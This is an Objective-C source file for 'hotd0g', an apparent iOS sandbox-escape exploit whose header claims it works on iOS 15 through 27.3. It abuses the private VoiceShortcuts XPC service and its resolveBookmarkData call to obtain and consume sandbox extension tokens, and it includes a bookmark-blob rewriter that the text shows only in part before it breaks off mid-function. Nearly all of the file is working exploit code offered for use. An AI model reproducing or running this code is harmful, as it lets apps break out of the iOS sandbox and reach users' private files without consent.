//
//  hotd0g.m
//  Hotd0g
//
//  Derived from hotd0g (https://github.com/lostfnm/hotd0g) by Simon Münch
//  (lostfnm), GPL-3.0. The XPC handshake, the bookmark TOC walk,
//  `RebuildWithKey:` and the PhotosFileProvider traversal are the upstream
//  PoC's; the wrapper/browser/probe screens are not carried over. If upstream
//  changes the wire details (the three-argument reply block, the 0x2070 key,
//  the 0x0101 record type), re-copy those pieces by hand rather than editing
//  them here: each is a measured detail, not a preference.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import <Foundation/Foundation.h>
#import <objc/message.h>
#import <objc/runtime.h>
#import <dlfcn.h>
#import <dirent.h>
#import <fcntl.h>
#import <errno.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <sys/syscall.h>
#import <sys/sysctl.h>
#import <mach/mach.h>
#import <stdarg.h>
#include <string.h>
#import <xpc/xpc.h>
#import <unistd.h>

#import "hotd0g.h"

#pragma mark - private symbols

// `sandbox_extension_consume` / `sandbox_extension_release` are not in the
// public SDK. Both are exported by libsystem, but resolving them through
// dlsym keeps the link honest on a system where one of them is gone.
typedef int64_t (*hd_consume_fn)(const char *token);
typedef int (*hd_release_fn)(int64_t handle);

static hd_consume_fn HDConsume(void) {
    static hd_consume_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (hd_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume"); });
    return fn;
}

static hd_release_fn HDRelease(void) {
    static hd_release_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (hd_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release"); });
    return fn;
}

#pragma mark - code signature

/// How this process was actually signed, and whether the embedded profile knows
/// about Siri. Diagnostic only: hotd0g needs no entitlement of its own, but when
/// a connection is refused the first thing to rule out is a re-signed build whose
/// `application-identifier` no longer matches its bundle id.
///
/// The check worth reading is `matchesBundle`: a sideload tool that renames the
/// bundle id without the matching App ID leaves an application-identifier that
/// points at a different app, and system services compare that.
NSDictionary<NSString *, id> *hd_signing(void) {
    NSMutableDictionary *info = [NSMutableDictionary dictionary];

    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    CFTypeRef (*createFromSelf)(CFAllocatorRef) =
        security ? (CFTypeRef (*)(CFAllocatorRef))dlsym(security, "SecTaskCreateFromSelf") : NULL;
    CFTypeRef (*copyValue)(CFTypeRef, CFStringRef, CFTypeRef *) =
        security ? (CFTypeRef (*)(CFTypeRef, CFStringRef, CFTypeRef *))dlsym(security,
            "SecTaskCopyValueForEntitlement") : NULL;

    NSString *siri = @"unknown";
    NSString *team = @"";
    NSString *appID = @"";
    if (createFromSelf && copyValue) {
        CFTypeRef task = createFromSelf(kCFAllocatorDefault);
        if (task) {
            CFTypeRef siriValue = copyValue(task, CFSTR("com.apple.developer.siri"), NULL);
            if (!siriValue) {
                siri = @"absent";
            } else {
                BOOL enabled = YES;
                if ([(__bridge id)siriValue isKindOfClass:[NSNumber class]]) {
                    enabled = [(__bridge id)siriValue boolValue];
                }
                siri = enabled ? @"present" : @"absent";
                CFRelease(siriValue);
            }
            CFTypeRef teamValue = copyValue(task, CFSTR("com.apple.developer.team-identifier"), NULL);
            if (teamValue) {
                if ([(__bridge id)teamValue isKindOfClass:[NSString class]]) {
                    team = [NSString stringWithString:(__bridge NSString *)teamValue];
                }
                CFRelease(teamValue);
            }
            CFTypeRef appValue = copyValue(task, CFSTR("application-identifier"), NULL);
            if (appValue) {
                if ([(__bridge id)appValue isKindOfClass:[NSString class]]) {
                    appID = [NSString stringWithString:(__bridge NSString *)appValue];
                }
                CFRelease(appValue);
            }
            CFRelease(task);
        }
    }

    // The embedded profile is a CMS blob whose plist payload is plain text, so a
    // byte search is enough to tell whether the profile carries the entitlement.
    NSString *profilePath = [[[NSBundle mainBundle] bundlePath]
        stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *profile = [NSData dataWithContentsOfFile:profilePath];
    BOOL profileHasSiri = NO;
    if (profile.length) {
        NSData *needle = [@"com.apple.developer.siri" dataUsingEncoding:NSUTF8StringEncoding];
        profileHasSiri = [profile rangeOfData:needle options:0
                                       range:NSMakeRange(0, profile.length)].location != NSNotFound;
    }

    NSString *bundleID = [NSBundle mainBundle].bundleIdentifier ?: @"";
    BOOL matches = appID.length > 0 && bundleID.length > 0
        && ([appID isEqualToString:bundleID]
            || [appID hasSuffix:[@"." stringByAppendingString:bundleID]]);

    info[@"bundleIdentifier"] = bundleID;
    info[@"applicationIdentifier"] = appID;
    info[@"teamIdentifier"] = team;
    info[@"siriEntitlement"] = siri;
    info[@"profilePresent"] = @(profile.length > 0);
    info[@"profileHasSiri"] = @(profileHasSiri);
    info[@"matchesBundle"] = @(matches);
    info[@"summary"] = [NSString stringWithFormat:
        @"bundle=%@ appid=%@ team=%@ siri=%@ profile=%@ siriInProfile=%@ 匹配=%@",
        bundleID.length ? bundleID : @"-",
        appID.length ? appID : @"-",
        team.length ? team : @"-",
        siri,
        profile.length ? @"yes" : @"no",
        profileHasSiri ? @"yes" : @"no",
        matches ? @"yes" : @"no"];
    return info;
}

#pragma mark - the daemon's protocol

/// `resolveBookmarkData:completion:` replies with a wrapper and an error — but
/// **how many** arguments that reply block carries differs between builds: the
/// published PoC sees three (wrapper, bookmark, error), and WCLab found two on
/// later systems. The arity is part of the wire signature: a block declared with
/// the wrong one makes the reply fail to decode, and the caller then sees a
/// misleading 4097 / INTERRUPTED with no error to read.
@protocol HDVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(id wrapper, NSData *bookmark, NSError *error))completion;
@end

/// One connection recipe. A machine that refuses the default combination may
/// still accept another, and which one works is not predictable across builds —
/// so each is tried, and the one that works is kept.
typedef struct {
    BOOL privileged;
    BOOL realProtocol;
    /// 0 = read the reply arity from the daemon's own protocol.
    NSInteger arity;
} HDStrategy;

static const HDStrategy kStrategies[] = {
    {NO,  YES, 0},
    {NO,  NO,  3},
    {NO,  NO,  2},
    {YES, YES, 0},
    {YES, NO,  3},
    {YES, NO,  2},
};
static const NSInteger kStrategyCount = sizeof(kStrategies) / sizeof(kStrategies[0]);

/// The strategy currently in use, and the reply arity it settled on.
static NSInteger gStrategyIndex = 0;
static NSInteger gReplyArity = 3;
/// Set when the connection was torn down (interrupted / invalidated / 4097 /
/// 4099) rather than the daemon answering with an error. Only a drop is worth
/// retrying or switching strategies for; an answer is an answer.
static BOOL gDropped = NO;

/// Read the reply block's object count out of the daemon's real protocol.
static NSInteger HDProxyArity(Protocol *real, BOOL useReal, NSInteger fallback) {
    if (!useReal || !real) return fallback ?: 3;
    struct objc_method_description description =
        protocol_getMethodDescription(real, NSSelectorFromString(@"resolveBookmarkData:completion:"),
                                      YES, YES);
    const char *types = description.types ? strstr(description.types, "@?<") : NULL;
    if (!types) return 3;
    types += 3;                       // past `@?<`
    if (*types == 'v') types++;       // `v` marks a void return inside the block signature
    NSInteger objects = 0;
    for (; *types && *types != '>'; types++) {
        if (*types == '@') objects++;
    }
    NSInteger arity = objects - 1;    // the first `@` is the block itself
    return (arity == 2 || arity == 3) ? arity : 3;
}

/// A bookmark of a path this app can already read. Used both as the probe target
/// and as the carrier's first step.
static NSData *HDBookmarkFor(NSString *path, NSString **outError) {
    NSError *bookmarkError = nil;
    NSData *bookmark = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                            includingResourceValuesForKeys:nil
                                                             relativeToURL:nil
                                                                     error:&bookmarkError];
    if (!bookmark.length && outError) {
        *outError = [NSString stringWithFormat:@"%@ %ld %@", bookmarkError.domain ?: @"?",
                     (long)bookmarkError.code, bookmarkError.localizedDescription ?: @""];
    }
    return bookmark;
}

static BOOL HDResolveWithStrategy(NSData *bookmark, NSString **outPath, NSData **outScope,
                                  NSString **outError, NSTimeInterval timeout,
                                  NSTimeInterval budget,
                                  NSMutableArray<NSString *> *trace);
static BOOL HDResolveWithStrategyLocked(NSData *bookmark, NSString **outPath, NSData **outScope,
                                        NSString **outError, NSTimeInterval timeout,
                                        NSTimeInterval budget,
                                        NSMutableArray<NSString *> *trace);
/// Serializes resolves for the whole process.
///
/// The bridge holds one connection, one `gAttemptSemaphore` and one
/// disconnect-on-drop flag; two resolves at once would overwrite each other's
/// semaphore and tear down each other's socket mid-handshake. The queue walking
/// the strategy ladder is therefore serialized here rather than made
/// thread-safe field by field — that would be more locks to get right around a
/// resource that only has to be capable of one call at a time.
static NSLock *HDResolveLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

/// Guards the strategy index and the Library inode cache. Separate from
/// HDResolveLock because they are also read outside a resolve (a grant asks
/// which recipe is current before it connects).
static NSLock *HDStateLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSInteger HDStrategyIndex(void) {
    [HDStateLock() lock];
    NSInteger index = gStrategyIndex;
    [HDStateLock() unlock];
    return index;
}

static void HDAdvanceStrategy(void) {
    [HDStateLock() lock];
    gStrategyIndex = (gStrategyIndex + 1) % kStrategyCount;
    [HDStateLock() unlock];
}
static int64_t HDConsumeToken(NSData *token);
static NSString *HDTokenClass(NSData *token);

#pragma mark - logging
#pragma mark - logging

static void (^gLogger)(NSString *) = nil;
static NSLock *LogLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

void hd_set_logger(void (^ _Nullable logger)(NSString *line)) {
    [LogLock() lock];
    gLogger = [logger copy];
    [LogLock() unlock];
}

static void L(NSString *format, ...) {
    [LogLock() lock];
    void (^sink)(NSString *) = gLogger;
    [LogLock() unlock];
    if (!sink) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    sink(line);
}

#pragma mark - paths and read-only facts

static NSString *NormalizedPrivatePath(NSString *path) {
    NSString *standardized = [path stringByStandardizingPath];
    if ([standardized hasPrefix:@"/var/"]) {
        return [@"/private" stringByAppendingString:standardized];
    }
    return standardized;
}

static NSInteger CountEntries(const char *path) {
    DIR *directory = opendir(path);
    if (!directory) return -1;
    NSInteger count = 0;
    struct dirent *entry = NULL;
    while ((entry = readdir(directory))) {
        if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, "..")) continue;
        count++;
    }
    closedir(directory);
    return count;
}

static NSDictionary<NSString *, id> *StatPath(NSString *path) {
    const char *cPath = path.fileSystemRepresentation;
    struct stat st;
    BOOL exists = lstat(cPath, &st) == 0;
    int statErrno = exists ? 0 : errno;
    NSMutableDictionary *out = [@{
        @"path": path,
        @"exists": @(exists),
        @"errnoValue": @(statErrno),
    } mutableCopy];
    if (!exists) return out;
    out[@"isDir"] = @(S_ISDIR(st.st_mode));
    out[@"size"] = @((unsigned long long)st.st_size);
    out[@"mode"] = @(st.st_mode & 07777);
    out[@"uid"] = @(st.st_uid);
    out[@"gid"] = @(st.st_gid);
    out[@"inode"] = @((unsigned long long)st.st_ino);
    out[@"mtime"] = @((double)st.st_mtimespec.tv_sec);
    out[@"readable"] = @(access(cPath, R_OK) == 0);
    out[@"writable"] = @(access(cPath, W_OK) == 0);
    BOOL isDir = S_ISDIR(st.st_mode);
    NSInteger entries = isDir ? CountEntries(cPath) : -1;
    out[@"listable"] = @(entries >= 0);
    out[@"entries"] = @(entries);
    return out;
}

NSDictionary<NSString *, id> *hd_stat(NSString *path) {
    return StatPath(NormalizedPrivatePath(path));
}

#pragma mark - connection

static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
/// Signalled when the connection is dropped while a resolve is in flight.
///
/// Without it a 4097 costs the whole attempt timeout: the reply block never
/// fires (there is no reply), so the wait runs to its limit — and the strategy
/// ladder spends its budget on the first recipe instead of reaching the others.
static dispatch_semaphore_t gAttemptSemaphore = nil;

static NSLock *ConnectLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static void LoadPrivateFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        void *handle = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, handle ? "ok" : "failed");
    }
}

/// Set by the connection's own handlers. A connection whose handler fired is a
/// corpse: handing it back on the next call reports the same failure forever,
/// because the control call then never reaches the daemon at all. The flag is a
/// plain int on purpose — the handlers must not take the connect lock (they can
/// run while a caller holds it), and a lost update only costs one extra rebuild.
static int gConnectionBroken = 0;

/// Drop the connection and everything built on it. Safe with no connection.
void hd_disconnect(void) {
    id conn = nil;
    [ConnectLock() lock];
    // Drop the proxy first: messaging it after the connection is invalidated is
    // what makes a later call trap instead of returning an error.
    gProxy = nil;
    conn = gConn;
    gConn = nil;
    gConnectionBroken = 0;
    [ConnectLock() unlock];
    @try {
        [conn invalidate];
    } @catch (NSException *exception) {
        L(@"断开连接时异常：%@", exception.reason ?: @"?");
    }
}

/// Connect with one strategy. A live connection is reused as-is: a working
/// socket is a working socket, and tearing it down to try another recipe would
/// throw away the only thing that currently works.
static NSDictionary<NSString *, id> *Connect(HDStrategy strategy) {
    if (gConnectionBroken) {
        L(@"上一次连接已被系统断开，重建");
        hd_disconnect();
    }
    [ConnectLock() lock];
    if (gProxy && gConn) {
        [ConnectLock() unlock];
        return @{ @"ok": @YES, @"reused": @YES, @"strategy": @(gStrategyIndex),
                  @"replyArity": @(gReplyArity) };
    }
    LoadPrivateFrameworks();

    Class connClass = NSClassFromString(@"NSXPCConnection");
    if (!connClass) {
        [ConnectLock() unlock];
        return @{ @"ok": @NO, @"error": @"这台系统上没有 NSXPCConnection" };
    }
    SEL initSelector = NSSelectorFromString(@"initWithMachServiceName:options:");
    if (![connClass instancesRespondToSelector:initSelector]) {
        [ConnectLock() unlock];
        return @{ @"ok": @NO, @"error": @"NSXPCConnection 不再接受 mach service 初始化" };
    }
    // NSXPCConnectionPrivileged is 1 << 12 (0x1000), not 1. Getting this wrong
    // does not merely fail the privileged attempt — it asks for an option set
    // nobody defines.
    NSUInteger options = strategy.privileged ? 0x1000 : 0;
    IMP initIMP = [connClass instanceMethodForSelector:initSelector];
    id (*initFn)(id, SEL, NSString *, NSUInteger) = (id (*)(id, SEL, NSString *, NSUInteger))initIMP;
    gConn = initFn([connClass alloc], initSelector, @"com.apple.siri.VoiceShortcuts.xpc", options);
    if (!gConn) {
        [ConnectLock() unlock];
        return @{ @"ok": @NO, @"error": @"无法创建到 VoiceShortcuts.xpc 的连接" };
    }

    // The interface is built from the daemon's REAL protocol when this strategy
    // asks for it and the framework is loaded; the local declaration is the
    // fallback, and its reply arity is the one the strategy names.
    Protocol *realProtocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    BOOL useReal = strategy.realProtocol && realProtocol != NULL;
    NSXPCInterface *interface = useReal
        ? [NSXPCInterface interfaceWithProtocol:realProtocol]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    gReplyArity = HDProxyArity(realProtocol, useReal, strategy.arity);
    L(@"interface: %@（arity %ld）", useReal ? @"系统真实协议" : @"本地声明", (long)gReplyArity);
    [gConn setRemoteObjectInterface:interface];
    [gConn setInterruptionHandler:^{
        gConnectionBroken = 1;
        gDropped = YES;
        if (gAttemptSemaphore) dispatch_semaphore_signal(gAttemptSemaphore);
        L(@"VoiceShortcuts 连接被中断");
    }];
    [gConn setInvalidationHandler:^{
        gConnectionBroken = 1;
        gDropped = YES;
        if (gAttemptSemaphore) dispatch_semaphore_signal(gAttemptSemaphore);
        L(@"VoiceShortcuts 连接已失效");
    }];
    [gConn resume];
    L(@"xpc: 已 resume（strategy %ld, options=0x%lx, arity %ld）",
      (long)gStrategyIndex, (unsigned long)options, (long)gReplyArity);

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        gDropped = YES;
        // End the wait now: this is the "no helper to talk to" case, and the
        // reply block is never going to run for it.
        if (gAttemptSemaphore) dispatch_semaphore_signal(gAttemptSemaphore);
        L(@"VoiceShortcuts 代理错误：%@ %ld %@", error.domain, (long)error.code,
          error.localizedDescription ?: @"");
    }];
    [ConnectLock() unlock];
    return @{ @"ok": @YES, @"reused": @NO, @"strategy": @(gStrategyIndex),
              @"replyArity": @(gReplyArity), @"options": @(options) };
}

/// The XPC entry points, resolved at runtime.
///
/// `xpc_connection_create_mach_service` is declared `unavailable` on iOS in the
/// SDK, but the symbol is in libxpc and this is the only way to ask a question
/// NSXPC cannot answer: does launchd hand out a live connection to this name,
/// or does the connection die before anything is sent? Resolving through dlsym
/// keeps the SDK's availability note out of the way without pretending the call
/// is public API.
typedef xpc_connection_t (*HDXPCCreateFn)(const char *, dispatch_queue_t, unsigned long);
typedef void (*HDXPCSetHandlerFn)(xpc_connection_t, void (^)(xpc_object_t));
typedef void (*HDXPCResumeFn)(xpc_connection_t);
typedef void (*HDXPCCancelFn)(xpc_connection_t);
typedef void (*HDXPCSendFn)(xpc_connection_t, xpc_object_t, dispatch_queue_t,
                            void (^)(xpc_object_t));
typedef xpc_object_t (*HDXPCDictCreateFn)(const void *, const void **, size_t);
typedef void (*HDXPCDictSetStringFn)(xpc_object_t, const char *, const char *);

#define HD_SYMBOL(type, name) ({ \
    static type pointer; \
    static dispatch_once_t once; \
    dispatch_once(&once, ^{ pointer = (type)dlsym(RTLD_DEFAULT, name); }); \
    pointer; \
})

typedef kern_return_t (*HDLookupFn)(mach_port_t, const char *, mach_port_t *);

/// `bootstrap_look_up` and the `bootstrap_port` global, resolved at runtime.
///
/// Both are public libSystem symbols, but the header (`servers/bootstrap.h`) and
/// these two names have been drifting in and out of the SDK headers for years;
/// dlsym answers the same question with no header dependency, and a missing
/// symbol is reported instead of failing the build.
static HDLookupFn HDLookup(void) {
    static HDLookupFn function;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        function = (HDLookupFn)dlsym(RTLD_DEFAULT, "bootstrap_look_up");
    });
    return function;
}

static mach_port_t HDBootstrapPort(void) {
    static mach_port_t port;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        mach_port_t *symbol = (mach_port_t *)dlsym(RTLD_DEFAULT, "bootstrap_port");
        port = symbol ? *symbol : MACH_PORT_NULL;
    });
    return port;
}

/// The last reachability reading, so asking twice costs nothing.
static NSDictionary<NSString *, id> *gReachability = nil;

/// One raw connection's fate: the peer pid, and what the connection did.
///
/// Two phases, because a MachServices job may be started at connect time or only
/// on the first message — and the two look identical if you never send anything:
///
///  1. resume, wait half a second, sample `xpc_connection_get_pid`;
///  2. if there is still no peer, send one small dictionary to trigger an
///     on-demand launch, wait again, sample again.
///
/// The pid is what makes the answer readable, so it is always part of the
/// string: `no pid / quiet` means launchd never started a process even after a
/// message; `pid 812 / quiet` means it did and the connection is fine;
/// `pid 812 / interrupted` means the process came up and then dropped us.
static NSString *HDRawXPCState(NSString *name) {
    HDXPCCreateFn create = HD_SYMBOL(HDXPCCreateFn, "xpc_connection_create_mach_service");
    HDXPCSetHandlerFn setHandler = HD_SYMBOL(HDXPCSetHandlerFn, "xpc_connection_set_event_handler");
    HDXPCResumeFn resume = HD_SYMBOL(HDXPCResumeFn, "xpc_connection_resume");
    HDXPCCancelFn cancel = HD_SYMBOL(HDXPCCancelFn, "xpc_connection_cancel");
    typedef pid_t (*HDPidFn)(xpc_connection_t);
    HDPidFn pidOf = HD_SYMBOL(HDPidFn, "xpc_connection_get_pid");
    if (!create || !setHandler || !resume) return @"symbol-missing";

    xpc_connection_t connection = create(name.UTF8String, NULL, 0);
    if (!connection) return @"create-failed";

    __block NSString *state = @"quiet";
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    setHandler(connection, ^(xpc_object_t event) {
        if (xpc_get_type(event) == XPC_TYPE_ERROR) {
            state = (event == XPC_ERROR_CONNECTION_INVALID) ? @"invalid"
                : (event == XPC_ERROR_CONNECTION_INTERRUPTED) ? @"interrupted" : @"error";
        } else {
            state = @"message";
        }
        dispatch_semaphore_signal(semaphore);
    });
    resume(connection);

    // Nothing is ever sent: the daemon hands the connection to nothing if the
    // job did not start, and an empty dictionary is exactly the kind of message
    // that makes a live peer close the connection on its own. Two pid samples,
    // 0.4 s apart, are enough to tell "no process" from "process, then dropped".
    dispatch_semaphore_wait(semaphore,
                            dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.4 * NSEC_PER_SEC)));
    pid_t pid = pidOf ? pidOf(connection) : -1;
    if (pid <= 0) {
        dispatch_semaphore_wait(semaphore,
                                dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.2 * NSEC_PER_SEC)));
        if (pidOf) pid = pidOf(connection);
    }
    if (cancel) cancel(connection);

    if (!pidOf) return state;
    return pid > 0 ? [NSString stringWithFormat:@"pid %d / %@", pid, state]
                   : [NSString stringWithFormat:@"no pid / %@", state];
}

NSDictionary<NSString *, id> *hd_reachability(void) {
    // Cached: the probe calls it before any NSXPC attempt and the log's failure
    // path asks again. Answering twice would spend another 1.2 s per name, and
    // the second answer would describe a daemon the first probe may have
    // disturbed — the first reading is the honest one.
    if (gReachability) return gReachability;
    NSArray<NSString *> *names = @[
        @"com.apple.siri.VoiceShortcuts.xpc",
        @"com.apple.siri.VoiceShortcuts",
        @"com.apple.shortcuts.VoiceShortcuts.xpc",
    ];
    NSMutableArray<NSDictionary *> *rows = [NSMutableArray array];
    HDLookupFn lookup = HDLookup();
    mach_port_t bootstrap = HDBootstrapPort();
    for (NSString *name in names) {
        NSString *state = nil;
        int code = -1;
        if (!lookup) {
            state = @"symbol-missing";
        } else {
            mach_port_t port = MACH_PORT_NULL;
            kern_return_t result = lookup(bootstrap, (const char *)name.UTF8String, &port);
            code = (int)result;
            if (result == KERN_SUCCESS) {
                state = @"registered";
                mach_port_deallocate(mach_task_self(), port);
            } else if (code == 1102) {
                state = @"unknown";
            } else if (code == 1100) {
                state = @"not-privileged";
            } else {
                state = [NSString stringWithFormat:@"lookup-%d", code];
            }
        }
        // Only a name launchd actually registered is worth a connection: the
        // other two are refused at lookup, and a raw connection would only
        // repeat that.
        NSString *raw = [state isEqualToString:@"registered"] ? HDRawXPCState(name) : @"";
        L(@"可达性 %@ → %@（%d），裸连接 %@", name, state, code,
          raw.length ? raw : @"跳过");
        [rows addObject:@{ @"name": name, @"state": state, @"code": @(code),
                           @"raw": raw }];
    }
    gReachability = @{ @"ok": @YES, @"services": rows };
    return gReachability;
}

NSDictionary<NSString *, id> *hd_probe(void) {
    NSDate *startDate = [NSDate date];
    NSMutableArray<NSString *> *trace = [NSMutableArray array];

    // The real attempt comes first, with nothing in front of it. An earlier
    // version ran a raw XPC reachability probe before this — a connection with
    // no NSXPC session behind it, plus a message the daemon never asked for —
    // and that is a plausible way to leave launchd's on-demand job worse off
    // than we found it. WCLab never touches the service except through
    // `resolveBookmarkData:`, and this now matches it.
    //
    // Target: a bookmark of this app's own Documents. Harmless (the app can
    // already read it), always buildable, and it exercises the exact method the
    // exploit needs.
    NSArray<NSString *> *documents =
        NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *target = documents.firstObject ?: NSTemporaryDirectory();
    NSString *bookmarkFailure = nil;
    NSData *bookmark = HDBookmarkFor(target, &bookmarkFailure);

    const NSInteger startStrategy = HDStrategyIndex();
    const NSInteger startArity = gReplyArity;

    NSString *resolvedPath = nil;
    NSData *scope = nil;
    NSString *resolveError = bookmarkFailure;
    BOOL ok = NO;
    if (bookmark.length) {
        // WCLab's numbers: a first attempt may wait 5 s for a daemon that is
        // still starting, and the whole ladder gets a generous budget because
        // the expensive case is waiting, not failing.
        ok = HDResolveWithStrategy(bookmark, &resolvedPath, &scope, &resolveError,
                                   5.0, 25.0, trace);
    }

    NSString *tokenClass = @"none";
    int64_t handle = -1;
    if (ok && scope.length) {
        tokenClass = HDTokenClass(scope);
        handle = HDConsumeToken(scope);
        if (handle > 0) hd_release(handle);
    }
    BOOL passed = ok && scope.length > 0;

    // Only now, and only for the report: what launchd says about the name. It
    // is read after the attempt so it cannot colour the attempt.
    NSDictionary<NSString *, id> *reachability = passed ? @{} : hd_reachability();

    NSMutableDictionary *out = [@{
        @"ok": @(passed),
        @"stage": passed ? @"done" : @"connect",
        @"strategy": @(startStrategy),
        @"replyArity": @(startArity),
        @"tokenClass": tokenClass,
        @"tokenBytes": @(scope.length),
        @"handle": @(handle),
        @"resolvedPath": resolvedPath ?: @"",
        @"attempts": trace,
        @"reachability": reachability[@"services"] ?: @[],
        @"ms": @([[NSDate date] timeIntervalSinceDate:startDate] * 1000),
    } mutableCopy];
    if (!passed) {
        out[@"error"] = resolveError ?: @"握手没有通过";
    }
    L(@"probe: %@（strategy %ld，arity %ld）", passed ? @"通过" : @"失败",
      (long)startStrategy, (long)startArity);
    return out;
}

#pragma mark - the bookmark blob

static uint32_t BMRead32(NSData *data, NSUInteger offset, BOOL *ok) {
    if (offset + 4 > data.length) { *ok = NO; return 0; }
    uint32_t value = 0;
    [data getBytes:&value range:NSMakeRange(offset, 4)];
    return OSSwapLittleToHostInt32(value);
}

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bookmark, NSUInteger header, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOffset = BMRead32(bookmark, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger base = header + tocOffset;
        uint32_t next = BMRead32(bookmark, base + 12, &ok);
        uint32_t count = BMRead32(bookmark, base + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = base + 20 + i * 12;
            uint32_t candidate = BMRead32(bookmark, entry, &ok);
            uint32_t offset = BMRead32(bookmark, entry + 4, &ok);
            if (!ok) break;
            if (candidate == key) return offset;
        }
        tocOffset = next;
    }
    return UINT32_MAX;
}

/// Raw bytes of the record a TOC key points at, with its type. Nil when absent.
static NSData *BMRecordFor(NSData *bookmark, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t header = BMRead32(bookmark, 12, &ok);
    if (!ok) return nil;
    uint32_t offset = BMKeyOffset(bookmark, header, key);
    if (offset == UINT32_MAX) return nil;
    NSUInteger base = header + offset;
    uint32_t length = BMRead32(bookmark, base, &ok);
    uint32_t type = BMRead32(bookmark, base + 4, &ok);
    if (!ok || base + 8 + length > bookmark.length) return nil;
    if (outType) *outType = type;
    return [bookmark subdataWithRange:NSMakeRange(base + 8, length)];
}

/// Appends one record and returns its new offset (relative to the header).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t length) {
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    uint32_t offset = (uint32_t)body.length;
    uint32_t littleLength = OSSwapHostToLittleInt32(length);
    uint32_t littleType = OSSwapHostToLittleInt32(type);
    [body appendBytes:&littleLength length:4];
    [body appendBytes:&littleType length:4];
    if (length) [body appendBytes:data length:length];
    while (body.length % 4) { uint8_t zero = 0; [body appendBytes:&zero length:1]; }
    return offset;
}

static uint32_t BMEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOffset, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records
/// (0x0601) hold child offsets, so children are emitted first and the offsets
/// rewritten afterwards.
static uint32_t BMEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOffset, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOffset == leafOldOffset && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes,
                        (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOffset)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = header + oldOffset;
    uint32_t length = BMRead32(source, base, &ok);
    uint32_t type = BMRead32(source, base + 4, &ok);
    if (!ok || base + 8 + length > source.length) { *bad = YES; return 0; }

    uint32_t newOffset;
    if (type == 0x0601) {
        NSMutableArray<NSNumber *> *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= length; i += 4) {
            uint32_t child = BMRead32(source, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(source, header, child, body, memo,
                                         leafOldOffset, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offsets = [NSMutableData data];
        for (NSNumber *child in children) {
